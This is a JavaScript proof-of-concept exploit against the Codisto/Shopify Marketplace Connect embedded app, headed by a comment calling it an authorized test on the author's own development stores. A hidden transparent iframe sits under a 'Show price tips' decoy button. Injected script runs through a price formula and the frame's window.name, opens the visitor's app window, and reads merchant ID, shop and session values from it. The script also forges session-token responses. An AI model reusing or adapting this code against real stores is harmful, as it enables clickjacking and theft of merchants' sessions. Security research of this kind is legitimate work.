/* Authorized security test, our own development stores only. Holds no secrets.
   #k=SKU number & a=ATTACKER_MERCHANT & p=PRODUCT & s=ATTACKER_SESSION & t=ATTACKER_TOKEN & v=1 shows the frame instead of hiding it
   The address of the frame is set once and never changed: no fragment, no popstate.
   The only script source is the price formula setTimeout(name), saved on SKU k in the attacker's own store. */
var d0=document.getElementById('zq2053');
d0.innerHTML='<pre id="zqlog" style="white-space:pre-wrap;word-break:break-all;font-size:14px;line-height:1.4"></pre>';
(function(){
  var p=new URLSearchParams(location.hash.slice(1)), L=document.getElementById('zqlog'), O='https://shopui.codisto.com';
  function log(x){L.textContent+=x+'\n';}
  /* Runs on shopui.codisto.com through the formula. Uses the visitor's own click to open the visitor's own app, then reads that window. */
  function steal(){
    if(window.zqdone) return; window.zqdone=1;
    var w=window.open('https://admin.shopify.com/apps/shopify-marketplace-connect/home','zqapp');
    parent.postMessage({zq:1,text:'formula runs on '+document.domain+' in the attacker\'s frame, merchant '+Codisto.MerchantID+', visitor\'s app opened: '+!!w},'*');
    var n=0,i=setInterval(function(){ n++; var k,f;
      try{ for(k=0;k<w.length;k++){ try{ f=w[k]; if(f.Codisto&&f.Codisto.MerchantID&&/session=/.test(f.location.search)){ clearInterval(i);
        var q=new URLSearchParams(f.location.search);
        parent.postMessage({zq:1,text:'read from the visitor\'s window '+f.location.origin+f.location.pathname+'\n  merchant='+f.Codisto.MerchantID+'\n  shop='+q.get('shop')+'\n  session='+q.get('session')},'*');
        setTimeout(function(){alert(document.domain);},1500);
        return; } }catch(e){} } }catch(e){ }
      if(n>120){clearInterval(i);parent.postMessage({zq:1,text:'nothing found'},'*');} },500);
  }
  var u=O+'/'+p.get('a')+'/listings/product/'+p.get('p')+'/skudetails/amazon/'+p.get('k')+'?embedded=1&host='+btoa(location.host+'/admin').replace(/=+$/,'')+'&session='+p.get('s');
  var v=p.get('v'), f=document.createElement('iframe'), box=document.createElement('div');
  box.style.cssText=v?'':'position:relative;width:300px;height:38px;overflow:hidden;background:#111;color:#fff;border-radius:8px;text-align:center;line-height:38px;font-size:16px';
  if(!v) box.textContent='Show price tips';
  f.style.cssText=v?'width:1000px;height:600px;border:1px solid #ccc':'position:absolute;left:-150px;top:-182px;width:1000px;height:600px;border:0;opacity:0';
  f.name='('+steal+')()'; f.src=u;
  addEventListener('message',function(e){ if(e.origin!==O) return; var d=e.data||{}; if(d.zq){ log(d.text); return; }
    var a=d.payload||{}; if(a.type==='APP::SESSION_TOKEN::REQUEST')
      e.source.postMessage({type:'dispatch',payload:{type:'APP::SESSION_TOKEN::RESPOND',group:'SessionToken',payload:{sessionToken:p.get('t')}}},O); });
  box.appendChild(f); d0.insertBefore(box,d0.firstChild);
})();
